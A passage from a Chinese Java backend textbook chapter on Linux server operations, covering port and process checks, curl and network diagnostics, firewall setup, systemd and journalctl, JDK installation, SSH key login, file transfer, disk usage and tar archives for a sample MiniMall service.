Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
```

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

tcp6 0 0 :::8080 :::\* LISTEN 4321/java

### lsof（list open files） 从“进程打开了哪些文件”的角度看问题，网络连接在 Linux 中也是一种文件：

**Shell**

sudo lsof -nP -i :8080 _# 谁在使用 8080 端口_ sudo lsof -p 4321 \| wc -l _# 4321 号进程打开了多少个文件（含连接）_

### 示例输出（Ubuntu 24.04）：

COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE NAME java 4321 minimall 9u IPv6 41235 0t0 TCP \*:8080 (LISTEN)

### -n 不把 IP 反查成主机名， -P 不把端口号翻译成服务名；不加 -P 时 8080 会显示成 /etc/services 里登

### 记的名字 http-alt ，初学者常被它弄糊涂。

## 50.11.2 curl 与 wget：在服务器上发请求 MUST KNOW

### 在服务器上用 curl 访问 localhost ，能把“应用本身有没有问题”和“网络有没有问题”分开：本机都访

### 问不了，就不用怀疑防火墙了。用法第 2.11.3 节已经详细介绍，这里看几个运维中最常用的写法：

**Shell**

curl -i http://localhost:8080/api/products/1 _# -i 同时显示响应头_ curl -s http://localhost:8080/api/products/42 _# -s 静默，不显示进度_

curl -s -X POST http://localhost:8080/api/orders \\ -H 'Content-Type: application/json' -d '{"items":\[{"productId":2,"quantity":1}\]}' curl -s -o /dev/null -w '%{http\_code} %{time\_total}s\\n' http://localhost:8080/api/products/1

### 运行结果：

HTTP/1.1 200 Content-Type: application/json

Transfer-Encoding: chunked Date: Mon, 02 Nov 2026 01:23:32 GMT

{"id":1,"categoryId":2,"name":"星辰 X1 智能手机","summary":"6.7 英寸 OLED ...", "price":3999.00,"stock":119,"status":"ON\_SALE"}

{"status":404,"code":"PRODUCT\_NOT\_FOUND","message":"商品不存在：id=42", "path":"/api/products/42","timestamp":"2026-11-02T01:23:32.616382100Z","errors":\[\]}

{"orderNo":"20261102012332690024215","totalAmount":5999.00,"status":"PENDING\_PAYMENT"} 200 0.006150s

（为便于阅读，JSON 在逗号后折了行。）404 返回的是第 35 章的统一错误体；订单号是 23 位的“UTC 毫 秒时间 + 6 位随机数”（全书约定）；最后一条丢弃响应体、只打印状态码和总耗时，适合写进脚本。在脚 本里判断接口是否健康，再加一个 -f ：HTTP 状态码 ≥ 400 时 curl 以退出码 22 失败，配合 if 使用 （50.16.3 节的部署脚本）。

### wget 更偏向下载文件： wget https://example.com/app.tar.gz 保存到当前目录， -c 断点续传， wget -qO- http://localhost:8080/actuator/health 把内容打印到屏幕（ -q 安静， -O- 输出到标准输出）。有些精简 系统只有其中一个，两个都要认识。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

## 50.11.3 ping、nc、ip：逐层确认 MUST KNOW

**Shell**

ping -c 3 192.168.56.10 _# Linux 的 ping 默认一直发，-c 指定次数_ nc -zv 127.0.0.1 3306 _# 只测 TCP 端口能否连上，不发送数据_

ip -br addr _# 本机各网卡的 IP 地址（-br 简洁格式）_ ip route _# 路由表，default via 后面是默认网关_

### 示例输出（Ubuntu 24.04，依次为 ping 的统计部分、nc 的成功与失败、ip 的两条命令）：

--- 192.168.56.10 ping statistics --- 3 packets transmitted, 3 received, 0% packet loss, time 2034ms

rtt min/avg/max/mdev = 0.398/0.421/0.452/0.022 ms Connection to 127.0.0.1 3306 port \[tcp/mysql\] succeeded!

nc: connect to 127.0.0.1 port 3316 (tcp) failed: Connection refused lo UNKNOWN 127.0.0.1/8 ::1/128

eth0 UP 172.28.144.2/20 fe80::215:5dff:fe3a:1b2c/64 default via 172.28.144.1 dev eth0 proto kernel

172.28.144.0/20 dev eth0 proto kernel scope link src 172.28.144.2

### 三件工具对应三层： ping 证明 IP 层可达（云服务器的安全组经常禁止 ICMP，ping 不通不代表机器不

### 在）； nc -zv 证明 TCP 端口可达； curl 证明应用层 HTTP 正常。上面的地址是 WSL2 的典型情况：WSL2 有自己的 172.x 网段，默认网关 172.28.144.1 就是 Windows 主机，在 WSL2 里访问 Windows 上的 MySQL 要用这个地址，而不是 localhost 。

## 50.11.4 防火墙：ufw 与 firewalld MUST KNOW

### 第 2.10.3 节讲过“两道门”：云平台的安全组在服务器外面，系统防火墙在服务器里面，两道门都放行，请 求才进得来。Ubuntu 的防火墙前端是 ufw（Uncomplicated Firewall），默认未启用：

**Shell**

sudo ufw allow OpenSSH _# 先放行 SSH！顺序不能反_ sudo ufw allow 8080/tcp _# 放行 8080（测试用，上线后改由 Nginx 对外）_

sudo ufw enable sudo ufw status

| sudo ufw delete allow 8080/tcp  | _# 删除一条规则_ |
| --- | --- |
| 示例输出（Ubuntu 24.04， | ufw status ）： |
| Status: active |  |
| To | Action From |
| -- | ------ ---- |
| OpenSSH | ALLOW Anywhere |
| 8080/tcp | ALLOW Anywhere |
| OpenSSH (v6) | ALLOW Anywhere (v6) |
| 8080/tcp (v6) | ALLOW Anywhere (v6) |
| Rocky/AlmaLinux 使用  | **firewalld**，默认已启用，规则加 --permanent 才能在重启后保留，加完要 -- |
| reload ： |  |

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**Shell**

```
sudo firewall-cmd --permanent --add-port=8080/tcpsudo firewall-cmd --reload
sudo firewall-cmd --list-ports
```

### 警告 启用防火墙之前，先放行 SSH

### 在一台只能通过 SSH 管理的云服务器上执行 `sudo ufw enable` 而没有先 `ufw allow OpenSSH` ，新的

SSH 连接会全部被拦下：当前会话也许还暂时连着（ufw 默认放行已经建立的连接），可一旦断开就再 也连不上，只能通过云平台控制台的“远程连接（VNC）”救援。ufw 在启用时会提示 `Command may` `disrupt existing ssh connections. Proceed with operation (y|n)?` ，看到这句话时，停下来确认 SSH 规则已经在列表里。

## 50.11.5 一张图串起进程与端口排查 MUST KNOW

### “接口访问不了”是后端最常收到的求助。不要一上来就怀疑网络，按下面的顺序从里到外一层层确认，每一 步都只用一条命令：

① 进程在吗？ systemctl status、jps

| 不在 | 在 |
| --- | --- |
| 看启动日志 | ② 在监听端口吗？ |
| journalctl -u minimall 没有启动卡住或端口配错找 Tomcat started 那一行 | ss -tlnp不通应用内部问题看状态码与错误日志 |

在

③ 服务器上 curl localhost 通吗？

通

④ 监听地址 是 127.0.0.1 吗？

是 否

改监听地址 ⑤ 从外面 或交给 Nginx 转发 nc -zv 通吗？

不通 通

防火墙 ufw 客户端地址、DNS

云安全组 或代理问题

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**调试训练** **Connection refused 与超时** **现象（Symptom）**：部署后在服务器上执行健康检查，curl 立刻失败；从笔记本访问云服务器的 8080，则是等了很久才失败。

**错误信息（Error Message）**：运行结果（curl 8.22；Ubuntu 24.04 自带的 curl 8.5 措辞略有不同， 写作 `Failed to connect to localhost port 8080 after 0 ms: Couldn't connect to server` ）：

```
curl: (7) Failed to connect to localhost:8080 after 1 ms: Could not connect to servercurl: (28) Connection timed out after 3009 milliseconds
```

**可能原因（Possible Causes）**：1. 应用没有启动或已经退出；2. 应用还在启动中，Tomcat 尚未开始 监听；3. 应用监听的不是 8080（配置了别的端口）；4. 连接被防火墙或安全组丢弃（表现为超时）。 **排查过程（Investigation）**：1. 先看错误类型：**拒绝（退出码 7）来得很快**，说明数据包到达了目标机 器，但那个端口上没有进程监听，对方内核直接回复了拒绝；**超时（退出码 28）**通常说明数据包在半路 被防火墙或安全组悄悄丢弃了。2. 对于拒绝： `systemctl status minimall` 看进程在不在， `sudo ss -` `tlnp | grep java` 看它监听的是哪个端口， `journalctl -u minimall -n 50` 看是不是启动失败了。3. 对 于超时：在服务器上 `curl localhost:8080` 能通，就检查 `sudo ufw status` 和云平台安全组的入站规 则。

**根本原因（Root Cause）**：本例中第一次失败是因为应用启动需要 9 秒左右，健康检查在 `systemctl` `start` 返回后立刻执行，Tomcat 还没开始监听；第二次失败是云安全组没有放行 8080。 **修复（Fix）**：健康检查要**循环重试一段时间**而不是只试一次（50.16.3 节部署脚本中的 `for` 循环，或 `curl --retry 30 --retry-connrefused --retry-delay 1` ）；在安全组中为自己的 IP 放行 8080。 **预防（Prevention）**：记住“拒绝看进程与端口，超时看防火墙与路由”；对外只开放 22、80、 443，应用端口留在内网，由 Nginx 转发（第 52 章）。

### 50.12 服务管理：systemd MUST KNOW

### 50.12.1 systemd 是什么 MUST KNOW

**systemd** 是现代 Linux 的**初始化系统（init system）** 与服务管理器：内核启动完成后运行的第一个进程 （PID 1）就是它，之后的所有服务都由它启动和看管。它管理的对象叫**单元（Unit）**，用一个文本文件描 述：

| **单元类型** | **描述什么** | **例子** |
| --- | --- | --- |
| `.service` | 一个服务进程 | `ssh.service` 、 `mysql.service` 、 `minimall.service` |
| `.timer` | 定时任务（可以替代 cron） | `logrotate.timer` |
| `.socket` | 监听端口，有连接时再启动服务 | `ssh.socket` |
| `.target` | 一组单元的“同步点”，相当于运行级别 | `multi-user.target` 、 `network-online.target` |

单元文件放在两个地方：软件包自带的在 `/usr/lib/systemd/system/` ，**管理员自己写的放在** `/etc/systemd/system/` ，后者优先级更高。MiniMall 的单元文件就是

`/etc/systemd/system/minimall.service` ，完整内容和逐行解释在 50.17.5 节。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 通俗理解 systemd 是这栋楼的物业管家

### 物业管家（systemd）手里有一本登记册（单元文件），写着每个住户（服务）该住哪间房、用什么身

### 份、早上几点开门营业。大楼一通电（开机），管家按登记册依次叫醒大家；某个住户突然晕倒（进程 崩溃），管家等 5 秒把他扶起来（自动重启）；每个人说的每句话（标准输出），管家都记在值班日志 （journal）里。你要做的只是告诉管家“启动”“停止”“看看他怎么样了”。

## 50.12.2 systemctl：启停与查看状态 MUST KNOW

| **命令** | **作用** |
| --- | --- |
| sudo systemctl start minimall | 启动 |
| sudo systemctl stop minimall | 停止：先发 SIGTERM，超时后发 SIGKILL |
| sudo systemctl restart minimall | 重启 |
| systemctl status minimall | 查看状态与最近几行日志 |
| sudo systemctl enable minimall | 设置开机自启（ --now 同时立即启动） |
| sudo systemctl disable minimall | 取消开机自启 |
| systemctl is-active minimall 、 is-enabled | 只输出一个词，适合脚本判断 |
| sudo systemctl daemon-reload | 修改单元文件后重新加载 |
| systemctl cat minimall | 显示单元文件的实际内容（含覆盖片段） |
| systemctl list-units --type=service --state=failed | 列出所有失败的服务 |
| sudo systemctl reset-failed minimall | 清除失败状态与重启计数 |

### start 与 enable 是两件独立的事： start 只管现在，重启服务器后不会自动起来； enable 只管将来，执 行完并不会立即启动。上线时一般写 sudo systemctl enable --now minimall 。示例输出（Ubuntu 24.04， systemctl status minimall ，长行已截断）：

- minimall.service - MiniMall Spring Boot application Loaded: loaded (/etc/systemd/system/minimall.service; enabled; preset: enabled)

 Active: active (running) since Mon 2026-11-02 10:21:05 UTC; 2min 13s ago Main PID: 4321 (java)

 Tasks: 41 (limit: 4598) Memory: 312.4M (peak: 318.0M)

 CPU: 18.532s CGroup: /system.slice/minimall.service

 └─4321 /usr/bin/java -Xms256m -Xmx512m -XX:+ExitOnOutOfMemoryError -Duser.ti...

Nov 02 10:21:05 minimall-dev systemd\[1\]: Started minimall.service - MiniMall Spring Boot application.

Nov 02 10:21:14 minimall-dev minimall\[4321\]: ... Started MiniMallApplication in 8.9 seconds ...

逐行读：第一行的圆点在终端里是彩色的，绿色正常、红色失败； Loaded 告诉你单元文件在哪、是否开机自 启； Active 是最重要的一行， active (running) 表示正在运行， failed 表示失败， activating (auto- restart) 表示刚崩溃、正在等待自动重启； Main PID 是主进程号； Memory 是整个服务实际占用的内存；最 下面是 journal 里最近的几行日志。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 常见错误 改了单元文件不执行 daemon-reload

### 错误做法：编辑 /etc/systemd/system/minimall.service ，把 -Xmx512m 改成 -Xmx1g ，然后直接 sudo

### systemctl restart minimall 。

**后果**：systemd 仍然使用内存中缓存的旧配置，新参数没有生效； systemctl status 会提示 Warning: The unit file, source configuration file or drop-ins of minimall.service changed on disk. Run 'systemctl daemon-reload' to reload units.

### 正确做法：每次修改单元文件后先 sudo systemctl daemon-reload 再 restart 。想只覆盖个别配置而

### 不改原文件，用 sudo systemctl edit minimall ，它会创建 /etc/systemd/system/minimall.service.d/override.conf ，保存后自动重新加载。

### 50.12.3 journalctl：看服务日志 MUST KNOW

### systemd 托管的服务写到标准输出和标准错误的内容，都被 journald 收集起来，用 journalctl 查看：

| **命令** | **作用** |
| --- | --- |
| journalctl -u minimall | 只看 minimall 服务的日志（ -u 即 unit） |
| journalctl -u minimall -f | 实时跟随，相当于 tail -f |
| journalctl -u minimall -n 100 --no-pager | 最近 100 行，直接输出而不进入分页器 |
| journalctl -u minimall --since "2026-11-02 10:00" --until "2026-11-02 10:30" | 时间范围（不写日期表示今天）；也可以写 "1 hourago" 、 today 、 yesterday |
| journalctl -u minimall -b | 只看本次开机以来的日志 |
| journalctl -u minimall --grep "ERROR" | 按正则过滤 |
| journalctl -u minimall -o cat | 只输出日志内容，去掉时间、主机名前缀 |
| journalctl -k | 内核日志，查 OOM Killer 时用（50.17.6 节） |
| journalctl --disk-usage 、 sudo journalctl --vacuum-size=500M | 查看日志占用的磁盘、清理到 500 MB 以内 |

### 示例输出（Ubuntu 24.04， journalctl -u minimall -n 3 ，长行已截断）：

Nov 02 10:21:14 minimall-dev minimall\[4321\]: 2026-11-02T10:21:14.302Z INFO 4321 --- \[minimall\] ... Nov 02 10:21:14 minimall-dev minimall\[4321\]: 2026-11-02T10:21:14.330Z INFO 4321 --- \[minimall\] ... Nov 02 10:23:41 minimall-dev minimall\[4321\]: 2026-11-02T10:23:41.815Z ERROR 4321 --- \[minimall\] ...

### 每行前面是 journald 加的前缀：时间、主机名、标识符 minimall （来自单元文件中的

### SyslogIdentifier=minimall ，不设置时显示进程名 java ）和 PID，冒号后面才是应用自己打印的内容。 journalctl 默认按服务器的时区显示时间，服务器时区是 UTC 时它和应用日志的时间一致；想强制按 UTC 显 示加 --utc 。

### 常见错误 用 journalctl -p err 找 Spring Boot 的错误

### 错误做法： journalctl -u minimall -p err ，想只看错误级别的日志，结果一条应用错误都没有。

### 原因： -p 过滤的是 journald 记录的系统日志级别。Java 应用写到标准输出的每一行，在 journald 看 来都是同一个默认级别（info），它并不理解行内的 ERROR 字样。 -p err 只能筛出 systemd 自己报告

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

的启动失败一类消息。

**正确做法**：用 `journalctl -u minimall --grep ERROR` ，或者 `journalctl -u minimall -o cat | grep -`

`A 30 ERROR` ，后者还能把堆栈一起带出来。

### 50.12.4 systemd 怎样托管一个 Java 应用 MUST KNOW

把前面的命令串起来，一个服务从启动、运行、崩溃到自动重启的完整过程如下（配置项的含义见 50.17.5 节）：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

systemctl enable --now minimall

读取单元文件与 EnvironmentFile

切换 User 与 WorkingDirectory

执行 ExecStart /usr/bin/java ... -jar 

minimall.jar

active (running) 标准输出与标准错误写入 

journald

| systemctl stop | 进程异常退出 | 否 |
| --- | --- | --- |
| 先 SIGTERM，超时再 SIGKILL | Restart=on-failure |  |
| inactive (dead) | 等待 RestartSec=5 秒 |  |

300 秒内已启动 5 次了吗？

是

failed

Start request repeated too 

quickly

**最佳实践** **生产环境一律交给 systemd（或容器）管理** `nohup java -jar &` 能跑，但它不会在崩溃后重启、不会开机自启、日志要自己重定向、很容易被人用 root 随手启动。systemd 一个十几行的单元文件就把这些全部解决了：指定运行用户、自动重启、开机

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

自启、日志统一进 journal， systemctl 一套命令管理所有服务，团队里每个人都会用。第 51 章容器化 以后，这些职责由 Docker 和编排平台承担，思路完全相同。

### 50.13 软件安装：apt / dnf 与 JDK 21 MUST KNOW

**包管理器**替你完成下载、校验签名、解决依赖、安装、升级、卸载的全过程。它从**软件源（repository）** 获 取软件， apt update 只是刷新“软件源里有哪些版本”的索引， apt upgrade 才真正升级已安装的软件。 Ubuntu/Debian 用 apt，Rocky/AlmaLinux 用 dnf：

| **作用** | **Ubuntu / Debian** | **Rocky / AlmaLinux** |
| --- | --- | --- |
| 刷新索引 | sudo apt update | sudo dnf makecache |
| 搜索 | apt search openjdk | dnf search openjdk |
| 查看详情 | apt show openjdk-21-jdk-headless | dnf info java-21-openjdk-devel |
| 安装 | sudo apt install -y 包名 | sudo dnf install -y 包名 |
| 卸载 | sudo apt remove 包名 | sudo dnf remove 包名 |
| 升级全部 | sudo apt upgrade | sudo dnf upgrade |
| 已安装的包 | apt list --installed | dnf list installed |
| 包里有哪些文件 | dpkg -L 包名 | rpm -ql 包名 |

在服务器上安装 JDK 21（第 3.4.3 节在桌面环境中装过一次）：

**Shell**

sudo apt update sudo apt install -y openjdk-21-jdk-headless

java -version readlink -f "$(which java)"

示例输出（Ubuntu 24.04；补丁版本号和日期随安全更新变化，这里用 x 代替）：

openjdk version "21.0.x" 2026-xx-xx OpenJDK Runtime Environment (build 21.0.x+y-Ubuntu-...)

OpenJDK 64-Bit Server VM (build 21.0.x+y-Ubuntu-..., mixed mode, sharing) /usr/lib/jvm/java-21-openjdk-amd64/bin/java

为什么选 openjdk-21-jdk-headless ？ headless 表示不带图形界面相关的库，服务器用不到它们；选 jdk 而不是只能运行程序的 jre ，是因为线上排查离不开 JDK 里的 jps 、 jcmd 、 jstack （第 15 章），多出的 几十 MB 磁盘非常值得。在 Rocky/AlmaLinux 上对应的包是 java-21-openjdk-devel （JDK）与 java-21- openjdk-headless （运行时）。

/usr/bin/java 其实是一串符号链接： /usr/bin/java → /etc/alternatives/java → 真正的 JDK。装了多 个版本时，用 sudo update-alternatives --config java 选择默认版本（RHEL 系是 sudo alternatives -- config java ）。如果团队要求与开发环境完全一致的 Temurin，按 Adoptium 官网说明添加它的 apt 源后 安装 temurin-21-jdk ，其余用法相同。

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

**常见错误** **服务器上只装了 JRE**

**错误做法**：为了“精简”，只安装 `openjdk-21-jre-headless` 。

**后果**：应用能跑，但出问题时 `jps: command not found` 、 `jstack: command not found` ，线上卡死时拿 不到线程转储，只能重启了事，现场全部丢失。

**正确做法**：服务器装 `openjdk-21-jdk-headless` ；容器镜像为了体积常常只用 JRE，那时的排查手段在

第 51 章讨论。

### 50.14 远程操作：ssh 密钥、scp 与 rsync MUST KNOW

### 50.14.1 密钥登录：为什么比密码好 MUST KNOW

密码登录有两个问题：密码可能被猜中（公网上的 22 端口每天都会遭到成千上万次自动猜测），每次登录都 要输入，也没法交给自动化脚本。**公钥认证（Public Key Authentication）** 用一对密钥代替密码：**私钥**留 在你的电脑上，绝不外传；**公钥**放到服务器的 `~/.ssh/authorized_keys` 中。登录时客户端要用私钥对本次会 话独有的数据做签名，服务器用公钥验证，只有持有私钥的人才能做出正确的签名（第 2.8.3 节的非对称加 密）：

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 你的电脑 ssh 服务器 sshd

### 建立加密通道，核对服务器的主机密钥

| 我是 deploy，想用这把公钥登录 |
| --- |
| 在 deploy 的 authorized\_keys 中查找这把公钥这把公钥在名单里，请出示私钥签名 |
| 用私钥对会话标识签名私钥从不离开本机 发送签名 |

### 用公钥验证签名

### 验证通过，登录成功

### 用 ssh-keygen 生成密钥对，推荐 Ed25519 算法（短、快、安全）。笔者在练习目录中生成了一对演示用的 密钥， -N "" 表示不设口令，只用于演示：

**Shell**

ssh-keygen -t ed25519 -C "you@laptop" -f ./id\_ed25519\_minimall -N ""

### 运行结果：

Generating public/private ed25519 key pair. Your identification has been saved in ./id\_ed25519\_minimall

Your public key has been saved in ./id\_ed25519\_minimall.pub The key fingerprint is:

SHA256:ZUtcqJzL8bAAV92P+ArQ6Fh0b1avoxcbdIhXrMCJPwM you@laptop The key's randomart image is:

+--\[ED25519 256\]--+ \| ..+ +.. \|

\| . o E.\*.o o \| \| + = \*== B \|

\| = B+X.\* + \| \| + +SO.\* o \|

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

\| . . = . \* \| \| . o = \|

\| o o \| \| . \|

+----\[SHA256\]-----+

### 真正使用时，执行 ssh-keygen -t ed25519 -C "you@laptop" ，按提示把密钥保存在默认的 ~/.ssh/id\_ed25519 ，并设置一个口令：私钥文件即使被人拷走，没有口令也用不了。 -C 只是一段备注，方 便在服务器上认出这是谁的公钥。

### 把公钥放到服务器上。Linux、macOS 和 WSL2 中有现成的 ssh-copy-id ，一条命令完成：

**Shell**

ssh-copy-id -i ~/.ssh/id\_ed25519.pub deploy@192.168.56.10

### Windows PowerShell 没有 ssh-copy-id ，分两步手动完成：先用 scp 把公钥传到服务器的临时位置，再登

### 录服务器把它追加到 authorized\_keys ：

**PowerShell**

scp $env:USERPROFILE\\.ssh\\id\_ed25519.pub deploy@192.168.56.10:/tmp/me.pub ssh deploy@192.168.56.10

**Shell**

mkdir -p ~/.ssh && chmod 700 ~/.ssh cat /tmp/me.pub \>\> ~/.ssh/authorized\_keys && chmod 600 ~/.ssh/authorized\_keys

rm /tmp/me.pub

### 之后 ssh deploy@192.168.56.10 就不再询问服务器密码了（设了口令的话，问的是本机私钥的口令，可以交 给 ssh-agent 记住）。确认密钥登录可用以后，第 52 章会在服务器上彻底禁用密码登录。

## 50.14.2 ~/.ssh/config：给服务器起个别名 MUST KNOW

### 每次输入用户名、IP、端口和密钥路径既慢又容易错。在本机的 ~/.ssh/config 中为每台服务器写一段配 置：

**~/.ssh/config**

\# 本地虚拟机（VirtualBox 仅主机网络） Host minimall-dev

 HostName 192.168.56.10 User deploy

 IdentityFile ~/.ssh/id\_ed25519\_minimall IdentitiesOnly yes

 ServerAliveInterval 60

\# 云服务器：SSH 改到了 2222 端口 Host minimall-prod

 HostName 203.0.113.10 Port 2222

 User deploy IdentityFile ~/.ssh/id\_ed25519\_minimall

### 从此 ssh minimall-dev 就够了， scp 、 rsync 、Git 也都认这个别名。 IdentitiesOnly yes 让 ssh 只尝试这 里指定的密钥（本机密钥多时，挨个尝试可能因次数过多被服务器拒绝）； ServerAliveInterval 60 每 60

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

### 秒发一次心跳，防止空闲连接被中间的网络设备断开。 ssh -G 别名 不连接服务器，只打印解析后的最终配 置，用来检查写得对不对：

**Shell**

ssh -G -F config minimall-dev \| grep -E '^(hostname\|user\|port\|identityfile\|identitiesonly) ' ssh -G -F config minimall-prod \| grep -E '^(hostname\|user\|port) '

### 运行结果（ -F config 指定笔者练习目录中的配置文件，日常使用不需要它）：

user deploy hostname 192.168.56.10

port 22 identitiesonly yes

identityfile ~/.ssh/id\_ed25519\_minimall user deploy

hostname 203.0.113.10 port 2222

### ssh 还能直接在服务器上执行一条命令后返回，这是部署脚本和 CI 流水线（第 53 章）的基础： ssh minimall-dev 'systemctl is-active minimall' 输出 active 就说明服务在运行。

## 50.14.3 scp 与 rsync：传文件 MUST KNOW

**Shell**

scp target/minimall-0.0.1-SNAPSHOT.jar minimall-dev:/tmp/ _# 上传_ scp minimall-dev:/opt/minimall/logs/minimall.log ./ _# 下载_

scp -P 2222 app.jar deploy@203.0.113.10:/tmp/ _# 端口用大写 -P_ scp -r config/ minimall-dev:/tmp/config/ _# 复制目录用 -r_

### 注意 scp 指定端口用大写 -P ，与 ssh 的小写 -p 不同，这是最常见的手误。OpenSSH 9.0 起， scp 底层 默认改用 SFTP 协议传输，命令用法不变。

### rsync 只传输有变化的部分，适合同步目录和大文件的反复上传，而且中断后可以续传。它要求两端都安装了 rsync（Git Bash 没有自带，在 WSL2 中使用）：

**Shell**

rsync -avz --progress target/minimall-0.0.1-SNAPSHOT.jar minimall-dev:/tmp/ rsync -avz -n --delete static/ minimall-dev:/opt/minimall/static/ _# -n 先演练_

### -a 归档模式（递归，保留权限、时间、符号链接）， -v 显示过程， -z 传输时压缩， --progress 显示进

### 度。两个容易出错的细节：源路径末尾有没有斜杠含义不同， static/ 表示“同步目录里的内容”， static 表示“把目录本身放进目标目录”，结果会多出一层 static/static ； --delete 会删除目标端多出来的文 件，路径写错就是一场事故，所以先加 -n （dry run，只演示不执行）看清楚再去掉。

### 调试训练 配好了公钥，仍然 Permission denied (publickey)

### 现象（Symptom）：在 WSL2 中把 Windows 上的私钥拷贝到 ~/.ssh/ 后连接服务器，被拒绝。

### 错误信息（Error Message）：示例输出（OpenSSH 客户端）：

@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@ @ WARNING: UNPROTECTED PRIVATE KEY FILE! @

@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

Permissions 0644 for '/home/you/.ssh/id\_ed25519\_minimall' are too open. It is required that your private key files are NOT accessible by others.

This private key will be ignored. Load key "/home/you/.ssh/id\_ed25519\_minimall": bad permissions

deploy@192.168.56.10: Permission denied (publickey).

### 可能原因（Possible Causes）：1. 本机私钥权限太宽，ssh 拒绝使用它；2. 服务器上 ~/.ssh 或

### authorized\_keys 的权限、属主不对，sshd 拒绝读取；3. 公钥放进了别的用户的家目录；4. 用错了私 钥（本机有多把密钥）。

### 排查过程（Investigation）：1. 客户端的警告已经指明了原因 1；2. 如果客户端没有警告，用 ssh -v

minimall-dev 查看详细过程，找 Offering public key 与 Authentications that can continue 两行， 确认用的是哪把钥匙；3. 能用其他方式登录服务器时，查看服务端日志 sudo journalctl -u ssh -n 20 ，权限问题会出现 Authentication refused: bad ownership or modes for directory /home/deploy/.ssh 。

### 根本原因（Root Cause）：从 Windows 拷来的私钥权限是 0644，任何人都能读，OpenSSH 出于安

### 全拒绝使用。

### 修复（Fix）：

**Shell**

chmod 600 ~/.ssh/id\_ed25519\_minimall _# 本机：私钥只有自己能读写_ chmod 700 ~/.ssh && chmod 600 ~/.ssh/authorized\_keys _# 服务器：目录 700，文件 600_

### 预防（Prevention）：记住“目录 700、私钥和 authorized\_keys 600”； authorized\_keys 的属主必 须是登录用户本人，用 sudo 帮别人添加公钥后记得 chown 。

### 警告 私钥就是钥匙本身

### 私钥文件（不带 .pub 的那个）等于服务器的钥匙：不要发到聊天群、不要提交到 Git 仓库、不要放进 Docker 镜像。怀疑泄露时，立即从所有服务器的 authorized\_keys 中删除对应的公钥并重新生成。给 CI 使用的部署密钥要单独生成、只授权给部署用户（第 53 章）。

### 50.15 磁盘、内存与压缩 MUST KNOW

## 50.15.1 df、du、free MUST KNOW

**Shell**

df -h _# 每个文件系统的容量与使用率_ df -i _# inode（文件个数）的使用率_

du -sh releases logs _# 这几个目录各占多少空间_ sudo du -h --max-depth=1 /var \| sort -h \| tail -n 5 _# 最大的几项，最后一行是 /var 合计_ free -h _# 内存与交换空间_

### 示例输出（Ubuntu 24.04， df -h 节选与 free -h ）：

Filesystem Size Used Avail Use% Mounted on /dev/sda1 39G 12G 27G 31% /

tmpfs 2.0G 0 2.0G 0% /dev/shm total used free shared buff/cache available

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

Mem: 3.8Gi 1.6Gi 695Mi 1.1Mi 1.8Gi 2.2Gi Swap: 0B 0B 0B

### du -sh releases logs 在笔者的部署目录中的运行结果（ releases/ 中有一个 jar）：

29M releases 40K logs

### 注意不要拿 app/ 来统计 jar 的大小：那里只有一个符号链接， du 默认不跟随链接，在 Linux 上只会显示几

### KB，jar 的真实占用要看 releases/ 。

### df 回答“磁盘还剩多少”， du 回答“空间被谁用了”，排查磁盘满时两者配合：先 df -h 找到满的分区，

再 du -h --max-depth=1 一层层往下找最大的目录。 free -h 中最容易误读的是 free 列：Linux 会把暂时 空闲的内存用作磁盘缓存（ buff/cache ），需要时随时释放，所以 free 很小是正常的，**判断内存够不够看** **available** 。很多云服务器默认没有交换空间（Swap 为 0），内存真的耗尽时，内核会直接杀进程（50.17.6 节的 OOM Killer）。

## 50.15.2 tar、gzip、zip MUST KNOW

### tar 把多个文件打成一个包，配合 gzip 压缩，是 Linux 上备份和分发文件的标准格式（ .tar.gz ）。记住四 个字母： c 创建、 x 解开、 t 列出内容，再加 z （gzip）、 v （显示过程）、 f （后面跟包的文件名）：

**Shell**

cd /opt/minimall tar -czvf backup/logs-20261102.tar.gz logs/ _# 打包并压缩_

tar -tzf backup/logs-20261102.tar.gz _# 只看包里有什么_ tar -xzvf backup/logs-20261102.tar.gz -C /tmp/restore _# 解压到指定目录_

### 运行结果（依次为三条命令的输出）：

logs/ logs/access\_log.2026-11-02.log

logs/minimall.log logs/

logs/access\_log.2026-11-02.log logs/minimall.log

logs/ logs/access\_log.2026-11-02.log

logs/minimall.log

### -C 目录 指定解压位置（目录要先存在），不写就解压到当前目录，可能覆盖同名文件，所以解压前先用 -t 看一眼。日志的压缩率很高：配套 sample-logs/ 中 33,304 字节的应用日志， gzip 之后只有 3,448 字节。 压缩过的日志不必解压就能查看：

**Shell**

gzip -k minimall.log.2026-11-02.0 _# -k 保留原文件，生成 .gz_ zgrep -c ERROR minimall.log.2026-11-02.0.gz

zcat minimall.log.2026-11-02.0.gz \| wc -l

### 运行结果：

3

Java 后端开发完整自学教材 · 第四卷 第 50 章 Linux 基础与服务器操作

